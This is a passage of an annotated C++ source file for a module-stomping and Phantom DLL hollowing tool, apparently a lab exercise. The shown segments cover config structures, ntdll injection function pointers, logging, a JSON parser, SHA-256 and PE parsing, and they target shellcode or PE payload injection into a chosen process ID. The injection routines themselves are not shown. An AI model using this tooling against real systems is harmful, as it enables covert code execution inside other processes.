    bool explicitConfig=false, cliLogLevel=false, cliDecoy=false, cliShell=false, cliPe=false, cliPid=false;
    bool selftest=false, inspectOnly=false, labOwned=false, restoreAfterCall=false, unmapAfterCall=false, help=false;
    std::string mode="module", payloadKind="shellcode", exportName="LabEntry";
    DWORD targetPid=0, waitMs=1500;  // waitMs 只控制收尾等待，不终止仍在运行的载荷线程
};
// 合并并校验后的运行配置：5 个占位符字段来自 CLI/环境/JSON/宏四层，其余字段复制自 CLI 专有选项。
struct Config {
    DWORD targetPid=1234, waitMs=1500;
    bool pidExplicit=false, jsonLoaded=false;
    std::string decoyDll, shellcodeFile, payloadPe, logLevel, mode, payloadKind, exportName;
    bool selftest=false, inspectOnly=false, labOwned=false, restoreAfterCall=false, unmapAfterCall=false;
};
// 载荷字节：shellcode 模式为 <SHELLCODE_FILE> 原始字节；pe 模式为 <PAYLOAD_PE> 入口所在节的演示切片。
struct Payload { std::vector<BYTE> bytes; bool fromPe=false; };
// PE 节摘要：节名、RVA、虚拟大小与文件原始偏移/大小，供 RVA→文件偏移换算与 .text 定位。
struct PeSec { std::string name; DWORD va=0, vsize=0, raw=0, rawSize=0; };
// PE 元数据：x64 校验后的映像大小、入口 RVA、.text 范围与导出目录；parsePeBuffer 填充，失败写 why。
struct PeInfo {
    WORD machine=0; DWORD sizeOfImage=0, entryRva=0, textRva=0, textVirtSize=0, textRaw=0, textRawSize=0;
    DWORD exportRva=0, exportSize=0; std::vector<PeSec> secs;
};
// 日志级别阈值：0=DEBUG、1=INFO、2=WARN、3=ERROR，loadConfig 校验 log_level 枚举后设置。
int g_logLevel = 1;
// 全局回滚状态：目标句柄、已加载模块/节映射、已覆写代码区备份与保护范围；LabGuard 析构时据此恢复。
HANDLE g_hProc=nullptr, g_hSection=nullptr;
PVOID g_modHandle=nullptr, g_viewBase=nullptr, g_patchAddr=nullptr, g_protBase=nullptr;
SIZE_T g_patchLen=0, g_protSize=0;
DWORD g_origProtect=0;
bool g_loadedByUs=false, g_viewAlive=false, g_patchApplied=false;
std::vector<BYTE> g_origBytes;
// ntdll 导出指针：resolveNtdll 校验模块路径后填充，供变体 B 与校验对照调用。
PFN_NtCreateSection g_pfnNtCreateSection=nullptr;
PFN_NtMapViewOfSection g_pfnNtMapViewOfSection=nullptr;
PFN_NtUnmapViewOfSection g_pfnNtUnmapViewOfSection=nullptr;
PFN_NtCreateThreadEx g_pfnNtCreateThreadEx=nullptr;
PFN_NtQueryVirtualMemory g_pfnNtQueryVirtualMemory=nullptr;
```

条件：见卡头前提；本段另需以 MSVC 19.3x x64 与 Windows SDK 10.0.22621 编译，`kernel32.lib`、`psapi.lib`、`bcrypt.lib` 可链接；`_WIN32_WINNT` 等宏在包含 `windows.h` 前定义，且程序按 x64 构建运行（`run` 中 `#ifndef _WIN64` 拒绝 32 位构建）。

检测/噪声：无独立行为，随主流程（配置合并、PE 解析、变体 A/B 与校验对照）触发；本段只有静态声明、全局指针与备份容器，不产生文件、进程、内存保护或模块加载事件。

### 2. JSON Lines 日志、编码转换与错误文本辅助

本段实现 `stderr` 上的 D02 JSON Lines 日志与文本辅助：`levelOf` 解析级别枚举，`clipUtf8`/`jsonEscape` 限长并按 RFC 8259 转义，`utcNow` 生成 UTC 毫秒时间戳，`emitLog` 写固定字段并按阈值过滤。`toWide` 先尝试严格 UTF-8 再回退系统 ANSI 代码页，使 JSON（UTF-8）与本地命令行路径都能转换；`winErr`/`ntStatusText`/`hexVal` 统一错误与地址的日志表示。

```cpp
// 模块镂空与PhantomDLL.cpp 第 2/17 段：JSON Lines 日志、UTF-8/宽字符转换与错误文本辅助
// levelOf：把日志级别名映射为 0..3 阈值；输入为配置值或日志常量，返回 -1 表示非 D02 枚举（配置校验归 E_ARG）。
int levelOf(const char* s) {
    if (!std::strcmp(s, "DEBUG")) return 0;
    if (!std::strcmp(s, "INFO")) return 1;
    if (!std::strcmp(s, "WARN")) return 2;
    if (!std::strcmp(s, "ERROR")) return 3;
    return -1;
}
// clipUtf8：把 UTF-8 文本截到不超过 maxBytes 字节，并在续字节处回退到码点首字节，避免截出半个字符破坏 JSON。
std::string clipUtf8(const std::string& s, size_t maxBytes) {
    if (s.size() <= maxBytes) return s;
    size_t cut = maxBytes;
    // 续字节形如 10xxxxxx；从截断点向前退到 UTF-8 首字节位置
    while (cut > 0 && (static_cast<unsigned char>(s[cut]) & 0xC0) == 0x80) --cut;
    return s.substr(0, cut);
}
// jsonEscape：按 RFC 8259 转义引号、反斜杠与 C0 控制字符；UTF-8 多字节原样保留，输出不含外层引号。
std::string jsonEscape(const std::string& s) {
    std::string out;
    for (unsigned char c : s) {
        // 引号与反斜杠前加转义符；可打印字节直接保留；其他控制字符转成 \u00XX
        if (c == '"' || c == '\\') { out += '\\'; out += static_cast<char>(c); }
        else if (c >= 0x20) out += static_cast<char>(c);
        else { char b[8]; std::snprintf(b, sizeof(b), "\\u%04x", c); out += b; }
    }
    return out;
}
// utcNow：取系统时钟生成 YYYY-MM-DDTHH:MM:SS.mmmZ 的 UTC 毫秒时间戳；gmtime_s 失败概率极低故不回退本地时区。
std::string utcNow() {
    auto ms = std::chrono::duration_cast<std::chrono::milliseconds>(
                  std::chrono::system_clock::now().time_since_epoch()).count();
    std::time_t sec = static_cast<std::time_t>(ms / 1000);
    std::tm utc{}; gmtime_s(&utc, &sec);
    char b[40];
    std::snprintf(b, sizeof(b), "%04d-%02d-%02dT%02d:%02d:%02d.%03lldZ", utc.tm_year + 1900, utc.tm_mon + 1,
                  utc.tm_mday, utc.tm_hour, utc.tm_min, utc.tm_sec, static_cast<long long>(ms % 1000));
    return b;
}
// emitLog：向 stderr 写单行 JSON Lines；输入级别数值与名称、事件名、rc、msg 及可选 err/bytes/duration_ms，无返回值。
// 失败分支：lvl < g_logLevel 直接丢弃；msg/err 截到 256 字节；写失败不影响退出码；session_id/task_id 恒空串。
void emitLog(int lvl, const char* levelName, const char* event, int rc, const std::string& msg,
             const char* err = nullptr, long long bytes = -1, long long durationMs = -1) {
    // 阈值过滤：低于当前日志级别的消息不输出，避免 DEBUG 细节淹没失败记录
    if (lvl < g_logLevel) return;
    std::string line = "{\"ts\":\"" + utcNow() + "\",\"level\":\"" + levelName +
        "\",\"component\":\"modhollow\",\"event\":\"" + jsonEscape(event) +
        "\",\"session_id\":\"\",\"task_id\":\"\",\"rc\":" + std::to_string(rc) +
        // msg 限长到 256 字节再转义，保证单行 JSON 结构与 D02 长度约束
        ",\"msg\":\"" + jsonEscape(clipUtf8(msg, 256)) + "\"";
    // 可选字段仅在提供时追加，不写 null 占位
    if (err) line += ",\"err\":\"" + jsonEscape(clipUtf8(err, 256)) + "\"";
    if (bytes >= 0) line += ",\"bytes\":" + std::to_string(bytes);
    if (durationMs >= 0) line += ",\"duration_ms\":" + std::to_string(durationMs);
    // 写 stderr 并刷新；管道/重定向失败不影响调用方状态或退出码
    std::fprintf(stderr, "%s\n", (line + "}").c_str());
    std::fflush(stderr);
}
// toWide：把 argv/环境变量/JSON 路径转 UTF-16；先严格按 UTF-8 尝试（JSON 来源），失败回退系统 ANSI 代码页（本地命令行）。
// 输入为空或转换失败返回空串；调用方在路径校验阶段拒绝空路径。
std::wstring toWide(const std::string& s) {
    if (s.empty()) return {};
    // MB_ERR_INVALID_CHARS 使非 UTF-8 字节直接失败，从而回退 CP_ACP 而非静默替换
    int n = MultiByteToWideChar(CP_UTF8, MB_ERR_INVALID_CHARS, s.c_str(), -1, nullptr, 0);
    UINT cp = (n > 0) ? CP_UTF8 : CP_ACP;
    // 按确定的代码页查询并分配所需 wchar_t 数量（含结尾 NUL）
    n = MultiByteToWideChar(cp, 0, s.c_str(), -1, nullptr, 0);
    if (n <= 0) return {};
    std::wstring w(static_cast<size_t>(n), L'\0');
    MultiByteToWideChar(cp, 0, s.c_str(), -1, &w[0], n);
    // 去掉结尾 NUL，保留纯路径文本
    w.resize(static_cast<size_t>(n - 1));
    return w;
}
// wideToUtf8：把 Windows 宽字符串按 UTF-8 编码返回，用于日志 msg 中的路径基名与标识；空串返回空串。
std::string wideToUtf8(const std::wstring& s) {
    if (s.empty()) return {};
    // 先查询 UTF-8 字节数，再一次性转换；失败返回空串不让日志流程中断
    int n = WideCharToMultiByte(CP_UTF8, 0, s.c_str(), static_cast<int>(s.size()), nullptr, 0, nullptr, nullptr);
    if (n <= 0) return {};
    std::string out(static_cast<size_t>(n), '\0');
    WideCharToMultiByte(CP_UTF8, 0, s.c_str(), static_cast<int>(s.size()), &out[0], n, nullptr, nullptr);
    return out;
}
// lowerAscii / lowerWide：统一大小写用于扩展名与路径前缀比较，避免 Windows 路径大小写差异造成误判。
std::string lowerAscii(std::string s) {
    for (auto& c : s) c = static_cast<char>(std::tolower(static_cast<unsigned char>(c)));
    return s;
}
std::wstring lowerWide(std::wstring s) {
    for (auto& c : s) c = static_cast<wchar_t>(std::towlower(c));
    return s;
}
// winErr：把 Win32 错误码格式化为固定英文文本，不调用 FormatMessage，避免系统本地化差异与额外分配。
std::string winErr(DWORD e) {
    char b[64]; std::snprintf(b, sizeof(b), "Win32 error %lu", static_cast<unsigned long>(e));
    return b;
}
// ntSuccess：NTSTATUS 最高位为 0 表示成功；NtMapViewOfSection 可返回正信息类状态 STATUS_IMAGE_NOT_AT_BASE，仍属成功。
bool ntSuccess(LONG st) { return st >= 0; }
// ntStatusText：把 NTSTATUS 格式化为 0x%08X 文本，保留正信息类状态原值供日志区分。
std::string ntStatusText(LONG st) {
    char b[32]; std::snprintf(b, sizeof(b), "0x%08lX", static_cast<unsigned long>(static_cast<ULONG>(st)));
    return b;
}
// hexVal：把地址、RVA 或大小格式化为 0x 前缀十六进制字符串，用于日志摘要。
std::string hexVal(ULONGLONG v) {
    char b[32]; std::snprintf(b, sizeof(b), "0x%llX", static_cast<unsigned long long>(v));
    return b;
}
```

条件：见卡头前提；本段另需 `stderr` 可写（重定向或写失败不影响退出码）；所有默认值仅用于隔离靶场，日志不打印完整路径正文、载荷字节或凭据。

检测/噪声：无独立行为，随主流程（配置加载、目标预检、变体 A/B、校验与回滚）触发；日志为本程序自产 JSON Lines 而非系统遥测，`stderr` 重定向文件由调用方创建并清理。

### 3. UTF-8 校验

本段以 `validUtf8` 在解析前逐码点校验配置文本，拒绝截断序列、非法续字节、过长编码、超 U+10FFFF 与 UTF-16 代理区码点。输入为完整配置文本，返回布尔值；失败由 `loadConfig` 归 `E_JSON`（退出 3）。

```cpp
// 模块镂空与PhantomDLL.cpp 第 3/17 段：UTF-8 校验
// validUtf8：按 RFC 3629 逐码点校验字节串；输入完整配置文本，返回 true 表示合法，false 表示截断、非法续字节、过长编码、越界或代理项。
bool validUtf8(const std::string& s) {
    size_t i = 0;
    // 逐码点扫描：i 指向当前码点首字节偏移
    while (i < s.size()) {
        // 按无符号字节读取，避免高位字节被当成负 char
        unsigned char c = static_cast<unsigned char>(s[i]);
        // ASCII 单字节直接跳过
        if (c < 0x80) { ++i; continue; }
        // 按首字节高位确定 2/3/4 字节序列长度，其余首字节模式非法
        size_t n = (c & 0xE0) == 0xC0 ? 2 : (c & 0xF0) == 0xE0 ? 3 : (c & 0xF8) == 0xF0 ? 4 : 0;
        // 剩余字节不足或长度前缀为 0 时立即拒绝
        if (!n || i + n > s.size()) return false;
        // 取首字节低位有效位作为码点初值
        unsigned int cp = c & (0x7F >> n);
        // 逐个校验续字节并拼出码点
        for (size_t k = 1; k < n; ++k) {
            // 续字节必须形如 10xxxxxx，否则拒绝
            unsigned char d = static_cast<unsigned char>(s[i + k]);
            if ((d & 0xC0) != 0x80) return false;
            // 把续字节低 6 位拼入码点
            cp = (cp << 6) | (d & 0x3F);
        }
        // 拒绝过长编码、大于 U+10FFFF 以及 D800..DFFF 代理区码点
        if ((n == 2 && cp < 0x80) || (n == 3 && cp < 0x800) || (n == 4 && cp < 0x10000) ||
            cp > 0x10FFFF || (cp >= 0xD800 && cp <= 0xDFFF)) return false;
        // 前移一个码点的字节数，继续扫描
        i += n;
    }
    // 全部字节合法后返回 true
    return true;
}
```

条件：见卡头前提；本段为纯内存字节校验，输入由 `loadConfig` 限制为 ≤1 MiB 且已去除 UTF-8 BOM。

检测/噪声：无独立行为，随主流程（配置加载）触发；不产生文件、进程或内存保护事件。

### 4. 最小严格 JSON 解析器

本段以 `MiniJson` 实现 RFC 8259 子集的单遍递归下降解析器，只提取 `target_pid`（要求非负十进制 uint32）与 `decoy_dll`、`shellcode_file`、`payload_pe`、`log_level` 四个字符串，拒绝重复键、尾随内容与超过 64 层的嵌套。字段类型不符记 `badType`（上层归 `E_VERIFY`），`target_pid` 负数/小数/溢出记 `badValue`（上层归 `E_ARG`），语法错误由 `parse()` 返回 false（上层归 `E_JSON`）；顶层未知键名记入 `unknownKeys` 供 WARN。

```cpp
// 模块镂空与PhantomDLL.cpp 第 4/17 段：最小严格 JSON 解析器
// MiniJson：只依赖标准库的严格 JSON 校验器；s 为外部文本引用，p 为游标，depth 限制嵌套深度防栈耗尽。
// 字段：hasPid/pidVal 提取 target_pid；hasDll/hasShell/hasPe/hasLevel 与对应字符串保存四个字符串字段；
// badType 标记字段类型不符（E_VERIFY）；badValue 标记目标 PID 负数/小数/溢出（E_ARG）；unknownKeys 记录顶层未知字段名供 WARN。
struct MiniJson {
    const std::string& s;
    size_t p = 0;
    int depth = 0;
    bool badType = false, badValue = false;
    bool hasPid = false, hasDll = false, hasShell = false, hasPe = false, hasLevel = false;
    UINT64 pidVal = 0;
    std::string dllVal, shellVal, peVal, levelVal;
    std::vector<std::string> unknownKeys;
    explicit MiniJson(const std::string& text) : s(text) {}
    // ws：跳过 JSON 允许的空格/制表/回车/换行，不改变其他字符与游标位置之外的状态。
    void ws() { while (p < s.size() && std::isspace(static_cast<unsigned char>(s[p]))) ++p; }
    // lit：在游标处匹配 true/false/null 字面量；成功时前移对应长度并返回 true，否则不移动游标。
    bool lit(const char* v) {
        size_t n = std::strlen(v);
        if (s.compare(p, n, v) != 0) return false;
        p += n; return true;
    }
    // hex4：读取 4 位十六进制码元写入 out；剩余不足 4 位或遇非十六进制字符返回 false。
    bool hex4(unsigned int& out) {
        if (p + 4 > s.size()) return false;
        out = 0;
        for (int k = 0; k < 4; ++k) {
            // 兼容大小写十六进制，非法字符记 d=-1
            char c = s[p++];
            int d = std::isdigit(static_cast<unsigned char>(c)) ? c - '0' :
                    (c >= 'a' && c <= 'f') ? c - 'a' + 10 : (c >= 'A' && c <= 'F') ? c - 'A' + 10 : -1;
            if (d < 0) return false;
            out = (out << 4) | static_cast<unsigned int>(d);
        }
        return true;
    }
    // appendUtf8：把 \\uXXXX 解码出的码点按 1–4 字节 UTF-8 追加到输出；输入已排除非法码点，无失败分支。
    static void appendUtf8(std::string& o, unsigned int cp) {
        // 按码点大小确定 UTF-8 字节长度
        unsigned int n = cp <= 0x7F ? 1 : cp <= 0x7FF ? 2 : cp <= 0xFFFF ? 3 : 4;
        // 先写后续字节（10xxxxxx），最后写首字节（n 位前导 1 + 数据位）
        for (unsigned int k = 1; k < n; ++k)
            o += static_cast<char>(0x80 | ((cp >> (6 * (n - 1 - k))) & 0x3F));
        o += static_cast<char>((n == 1 ? 0 : (0xFF << (8 - n)) & 0xFF) | (cp >> (6 * (n - 1))));
    }
    // parseString：解析以双引号起始的 JSON 字符串并解码转义写入 out；返回 true 表示闭合，未闭合、控制字符、非法转义或孤立代理项返回 false。
    bool parseString(std::string& out) {
        if (p >= s.size() || s[p++] != '"') return false;
        out.clear();
        while (p < s.size()) {
            // 逐字节读取；原始控制字符（<0x20）按 RFC 8259 非法
            unsigned char c = static_cast<unsigned char>(s[p++]);
            if (c == '"') return true;
            if (c < 0x20) return false;
            // 普通字节（含 UTF-8 多字节序列）原样追加
            if (c != '\\') { out += static_cast<char>(c); continue; }
            // 反斜杠后必须跟转义类型字符，末尾孤立反斜杠非法
            if (p >= s.size()) return false;
            char e = s[p++];
            switch (e) {
                case '"': out += '"'; break; case '\\': out += '\\'; break;
                case '/': out += '/'; break; case 'b': out += '\b'; break;
                case 'f': out += '\f'; break; case 'n': out += '\n'; break;
                case 'r': out += '\r'; break; case 't': out += '\t'; break;
                case 'u': {
                    // 读 4 位码元；高代理必须紧跟 \\uXXXX 低代理，孤立低代理非法
                    unsigned int cp = 0;
                    if (!hex4(cp)) return false;
                    if (cp >= 0xD800 && cp <= 0xDBFF) {
                        if (p + 2 > s.size() || s[p] != '\\' || s[p + 1] != 'u') return false;
                        p += 2; unsigned int lo = 0;
                        if (!hex4(lo) || lo < 0xDC00 || lo > 0xDFFF) return false;
                        // 按 UTF-16 代理对公式合并为补充平面码点
                        cp = 0x10000 + ((cp - 0xD800) << 10) + (lo - 0xDC00);
                    } else if (cp >= 0xDC00 && cp <= 0xDFFF) return false;
                    // 码点转为 UTF-8 追加到输出后结束转义分支
                    appendUtf8(out, cp);
                    break;
                }
                default: return false;
            }
        }
        return false;
    }
    // digits：消费至少一位十进制数字并返回是否成功，供数值词法复用。
    bool digits() {
        if (p >= s.size() || !std::isdigit(static_cast<unsigned char>(s[p]))) return false;
        while (p < s.size() && std::isdigit(static_cast<unsigned char>(s[p]))) ++p;
        return true;
    }
    // parseNumberSyntax：按 RFC 8259 校验可选负号、整数、小数与指数语法，禁止前导零；只验证语法，不转换数值。
    bool parseNumberSyntax() {
        if (p < s.size() && s[p] == '-') ++p;
        if (p < s.size() && s[p] == '0') ++p;
        else if (!digits()) return false;
        // 可选小数部分：小数点后至少一位数字
        if (p < s.size() && s[p] == '.') { ++p; if (!digits()) return false; }
        // 可选指数部分：e/E 加可选符号加至少一位数字
        if (p < s.size() && (s[p] == 'e' || s[p] == 'E')) {
            ++p; if (p < s.size() && (s[p] == '+' || s[p] == '-')) ++p;
            if (!digits()) return false;
        }
        return true;
    }
    // parseValue：解析并校验任意 JSON 值；对象分支拒绝重复键并提取本卡 5 个字段，数组仅校验语法，其余按字面量/数值处理。
    // 失败分支：depth 超过 64 或任意分支语法错误返回 false；类型/数值语义问题只置 badType/badValue 而不中断语法解析。
    bool parseValue() {
        // 嵌套深度上限 64，防止深嵌套耗尽调用栈
        if (++depth > 64) return false;
        ws();
        bool ok = false;
        if (p < s.size()) {
            char c = s[p];
            std::string tmp;
            if (c == '{') {
                // 对象：局部 keys 记录已见键名，用于拒绝重复键
                ++p; ws(); std::vector<std::string> keys; ok = true;
                if (p < s.size() && s[p] == '}') ++p;
                else for (;;) {
                    // 读取键名；非字符串或重复键按语法错误处理
                    std::string key;
                    ws();
                    if (!parseString(key)) { ok = false; break; }
                    if (std::find(keys.begin(), keys.end(), key) != keys.end()) { ok = false; break; }
                    keys.push_back(key); ws();
                    // 键后必须是冒号，随后跳过空白等待值
                    if (p >= s.size() || s[p++] != ':') { ok = false; break; }
                    ws();
                    // 取字符串字段的辅助 lambda：值不是字符串时记 badType，仍完整解析该值以区分语法与类型错误
                    auto takeString = [&](bool& has, std::string& dst) -> bool {
                        has = true; ws();
                        if (p < s.size() && s[p] == '"') return parseString(dst);
                        badType = true;
                        return parseValue();
                    };
                    if (key == "target_pid") {
                        hasPid = true; ws();
                        // 仅当值以负号或数字开头时走数值语法；字符串/对象/布尔等记类型错误
                        if (p < s.size() && (s[p] == '-' || (s[p] >= '0' && s[p] <= '9'))) {
                            size_t st = p;
                            if (!parseNumberSyntax()) { ok = false; break; }
                            std::string num = s.substr(st, p - st);
                            // 负数、小数或指数形式不符合 uint32 字段语义，归 badValue
                            if (num.find_first_of("-.eE") != std::string::npos) badValue = true;
                            else {
                                // 逐位按十进制解析，超过 UINT32_MAX 同样归 badValue
                                UINT64 v = 0; bool over = false;
                                for (char ch : num) {
                                    UINT64 d = static_cast<UINT64>(ch - '0');
                                    if (v > (4294967295ULL - d) / 10) { over = true; break; }
                                    v = v * 10 + d;
                                }
                                if (over || v > 4294967295ULL) badValue = true; else pidVal = v;
                            }
                        } else { badType = true; if (!parseValue()) { ok = false; break; } }
                    } else if (key == "decoy_dll") {
                        if (!takeString(hasDll, dllVal)) { ok = false; break; }
                    } else if (key == "shellcode_file") {
                        if (!takeString(hasShell, shellVal)) { ok = false; break; }
                    } else if (key == "payload_pe") {
                        if (!takeString(hasPe, peVal)) { ok = false; break; }
                    } else if (key == "log_level") {
                        if (!takeString(hasLevel, levelVal)) { ok = false; break; }
                    } else {
                        // 未知字段只做语法校验，顶层未知键名记下供 WARN，不记录其值
                        if (depth == 1) unknownKeys.push_back(key);
                        if (!parseValue()) { ok = false; break; }
                    }
                    // 键值对之后只允许逗号继续或右花括号结束
                    ws();
                    if (p >= s.size()) { ok = false; break; }
                    if (s[p] == ',') { ++p; continue; }
                    if (s[p] == '}') { ++p; break; }
                    ok = false; break;
                }
            } else if (c == '[') {
                // 数组：逐元素递归校验，允许空数组
                ++p; ws(); ok = true;
                if (p < s.size() && s[p] == ']') ++p;
                else for (;;) {
                    if (!parseValue()) { ok = false; break; }
                    ws();
                    if (p >= s.size()) { ok = false; break; }
                    if (s[p] == ',') { ++p; continue; }
                    if (s[p] == ']') { ++p; break; }
                    ok = false; break;
                }
            } else if (c == '"') ok = parseString(tmp);
            else if (c == 't') ok = lit("true");
            else if (c == 'f') ok = lit("false");
            else if (c == 'n') ok = lit("null");
            else ok = parseNumberSyntax();
        }
        --depth;
        return ok;
    }
    // parse：整个配置的入口；先跳空白解析顶层值，解析结束后必须只剩空白且游标在末尾，尾随内容判失败。
    bool parse() { ws(); return parseValue() && (ws(), p == s.size()); }
};
```

条件：见卡头前提；本段只做内存字节校验与 JSON 文本解析，输入文本已在 `loadConfig` 中限制为 ≤1 MiB、无 BOM、顶层为对象；`MiniJson` 持有文本引用，解析期间文本必须保持有效。

检测/噪声：无独立行为，随主流程（配置加载）触发；纯内存处理，不产生文件、进程、网络或内存保护事件。

### 5. SHA-256 摘要与有界文件读取

本段提供磁盘/内存对照所需的 `sha256Hex`（经 BCrypt CNG 计算 32 字节摘要并转小写十六进制）与 `readFileBounded`（对配置/载荷/DLL 统一做大小上限、错误码归类与句柄关闭）。`readFileBounded` 以 `FILE_SHARE_READ|WRITE|DELETE` 打开，允许读取目标进程已加载的 DLL；文件缺失按 `E_NOT_FOUND`（1）、拒绝访问按 `E_PERM`（4）、超过上限按 `E_ARG`（1），其他读失败按 `E_INTERNAL`（2）。

```cpp
// 模块镂空与PhantomDLL.cpp 第 5/17 段：SHA-256 摘要与有界文件读取
// sha256Bytes：用 BCrypt CNG 计算任意字节缓冲的 SHA-256；输入数据指针与长度、输出 32 字节摘要，返回 true 表示成功。
// 失败分支：算法打开、哈希对象创建、数据追加或结果提取任一返回非 0 时返回 false，由调用方决定是否报错或按不一致处理。
bool sha256Bytes(const BYTE* data, SIZE_T len, BYTE out[32]) {
    BCRYPT_ALG_HANDLE alg = nullptr; BCRYPT_HASH_HANDLE hash = nullptr;
    // 打开 SHA-256 算法提供者；不申请 HMAC 标志
    if (BCryptOpenAlgorithmProvider(&alg, BCRYPT_SHA256_ALGORITHM, nullptr, 0) != 0) return false;
    // 创建哈希对象；失败时先释放算法句柄再返回
    if (BCryptCreateHash(alg, &hash, nullptr, 0, nullptr, 0, 0) != 0) {
        BCryptCloseAlgorithmProvider(alg, 0);
        return false;
    }
    // 追加全部数据并提取 32 字节摘要；长度按 ULONG 传入，调用方已限制文件 ≤64 MiB
    bool ok = BCryptHashData(hash, reinterpret_cast<PUCHAR>(const_cast<BYTE*>(data)), static_cast<ULONG>(len), 0) == 0 &&
              BCryptFinishHash(hash, out, 32, 0) == 0;
    // 按创建逆序销毁哈希对象与算法句柄，避免 CNG 句柄泄漏
    BCryptDestroyHash(hash);
    BCryptCloseAlgorithmProvider(alg, 0);
    return ok;
}
// sha256Hex：计算 SHA-256 并输出 64 位小写十六进制字符串；输入数据与长度，摘要失败返回空串（调用方按不一致/校验失败处理）。
std::string sha256Hex(const BYTE* data, SIZE_T len) {
    BYTE digest[32] = {};
    if (!sha256Bytes(data, len, digest)) return {};
    // 每个摘要字节转两位小写十六进制
    static const char kHex[] = "0123456789abcdef";
    std::string out; out.reserve(64);
    for (int i = 0; i < 32; ++i) {
        out.push_back(kHex[digest[i] >> 4]);
        out.push_back(kHex[digest[i] & 0x0F]);
    }
    return out;
}
// readFileBounded：只读方式分块读取文件并限制最大字节数；输入路径、上限与用途名，返回内容字节，失败按 D02 抛 CardError。
// 错误分类：不存在→E_NOT_FOUND(1)，拒绝访问→E_PERM(4)，超过上限→E_ARG(1)，其他读失败→E_INTERNAL(2)；所有分支关闭句柄。
std::vector<BYTE> readFileBounded(const std::wstring& path, SIZE_T maxBytes, const char* what) {
    // 共享读写删打开：目标已映射/加载的 DLL 仍可被本进程只读打开
    HANDLE h = CreateFileW(path.c_str(), GENERIC_READ, FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
                           nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h == INVALID_HANDLE_VALUE) {
        DWORD e = GetLastError();
        if (e == ERROR_FILE_NOT_FOUND || e == ERROR_PATH_NOT_FOUND)
            throw CardError(1, "E_NOT_FOUND", std::string(what) + " not found: " + winErr(e));
        if (e == ERROR_ACCESS_DENIED)
            throw CardError(4, "E_PERM", std::string(what) + " open denied: " + winErr(e));
        throw CardError(2, "E_INTERNAL", std::string(what) + " open failed: " + winErr(e));
    }
    std::vector<BYTE> out; out.reserve(4096);
    BYTE buf[8192];
    // 循环读取直到 EOF；每次检查累计大小不越过上限，超限立即关句柄拒绝
    for (;;) {
        DWORD got = 0;
        if (!ReadFile(h, buf, sizeof(buf), &got, nullptr)) {
            DWORD e = GetLastError(); CloseHandle(h);
            if (e == ERROR_ACCESS_DENIED) throw CardError(4, "E_PERM", std::string(what) + " read denied: " + winErr(e));
            throw CardError(2, "E_INTERNAL", std::string(what) + " read failed: " + winErr(e));
        }
        if (got == 0) break;
        if (out.size() + got > maxBytes) {
            CloseHandle(h);
            throw CardError(1, "E_ARG", std::string(what) + " exceeds size limit: " + winErr(ERROR_FILE_TOO_LARGE));
        }
        out.insert(out.end(), buf, buf + got);
    }
    CloseHandle(h);
    return out;
}
```

条件：见卡头前提；本段另需 `bcrypt.dll`（Windows 7+ 系统自带，随 `bcrypt.lib` 链接）与可读的目标文件；对目标 DLL 的只读打开不改变其共享锁或模块状态。

检测/噪声：读取磁盘 DLL/载荷会在操作端产生普通文件读；`BCrypt*` 为本地 CPU/CNG 运算，不写文件、不发网络请求，也不在目标进程产生模块加载或内存事件。

### 6. PE 头/节表解析与 RVA→文件偏移换算

本段实现 `alignUp64`/`alignDown64`、`parsePeBuffer` 与 `peRvaToOffset`。`parsePeBuffer` 校验 DOS 签名、`e_lfanew` 范围、PE 签名、`AMD64` 机器类型、PE32+ 可选头与节表边界，提取 `SizeOfImage`、`AddressOfEntryPoint`、导出目录及 `.text` 的虚拟大小与文件范围；`peRvaToOffset` 按节映射把 RVA 换算成文件偏移，供导出表解析与 `<PAYLOAD_PE>` 入口取字节使用。

```cpp
// 模块镂空与PhantomDLL.cpp 第 6/17 段：PE 头/节表解析与 RVA→文件偏移换算
// alignUp64 / alignDown64：按 2 的幂对齐地址/大小；输入值与对齐粒度，返回对齐后的 UINT64，用于 .text 页范围计算。
UINT64 alignUp64(UINT64 v, UINT64 a) { return (v + a - 1) & ~(a - 1); }
UINT64 alignDown64(UINT64 v, UINT64 a) { return v & ~(a - 1); }
// parsePeBuffer：解析磁盘/内存缓冲中的 x64 PE 头与节表，填充 PeInfo；输入文件字节与输出结构，失败返回 false 并写 why。
// 校验项：DOS/PE 签名、e_lfanew 与节表不越界、Machine=AMD64、Magic=PE32+、SizeOfImage 与入口 RVA 合法、.text 有文件数据。
bool parsePeBuffer(const std::vector<BYTE>& b, PeInfo& info, std::string& why) {
    info = PeInfo{};
    // 至少容纳 DOS 头，先校验 MZ 再读取 e_lfanew
    if (b.size() < sizeof(IMAGE_DOS_HEADER)) { why = "file smaller than DOS header"; return false; }
    const auto* dos = reinterpret_cast<const IMAGE_DOS_HEADER*>(b.data());
    if (dos->e_magic != IMAGE_DOS_SIGNATURE) { why = "missing MZ signature"; return false; }
    LONG lfanew = dos->e_lfanew;
    // e_lfanew 必须在 DOS 头之后且 NT 头完整落在缓冲内，防止越界读取
    if (lfanew < static_cast<LONG>(sizeof(IMAGE_DOS_HEADER)) ||
        static_cast<SIZE_T>(lfanew) + sizeof(IMAGE_NT_HEADERS64) > b.size()) {
        why = "e_lfanew outside file"; return false;
    }
    const auto* nt = reinterpret_cast<const IMAGE_NT_HEADERS64*>(b.data() + lfanew);
    // NT 签名、x64 机器类型与 PE32+ 可选头三重校验，拒绝 x86 或畸形映像
    if (nt->Signature != IMAGE_NT_SIGNATURE) { why = "missing PE signature"; return false; }
    if (nt->FileHeader.Machine != IMAGE_FILE_MACHINE_AMD64) { why = "image is not x64 (machine mismatch)"; return false; }
    if (nt->OptionalHeader.Magic != IMAGE_NT_OPTIONAL_HDR64_MAGIC) { why = "optional header is not PE32+"; return false; }
    info.machine = nt->FileHeader.Machine;
    info.sizeOfImage = nt->OptionalHeader.SizeOfImage;
    info.entryRva = nt->OptionalHeader.AddressOfEntryPoint;
    // 映像大小与入口 RVA 必须为合理值，否则后续页范围与落点校验无法成立
    if (info.sizeOfImage == 0 || info.entryRva >= info.sizeOfImage) { why = "SizeOfImage or entry RVA invalid"; return false; }
    // 导出目录仅在 DataDirectory 项数覆盖 IMAGE_DIRECTORY_ENTRY_EXPORT 时读取
    if (nt->OptionalHeader.NumberOfRvaAndSizes > IMAGE_DIRECTORY_ENTRY_EXPORT) {
        info.exportRva = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT].VirtualAddress;
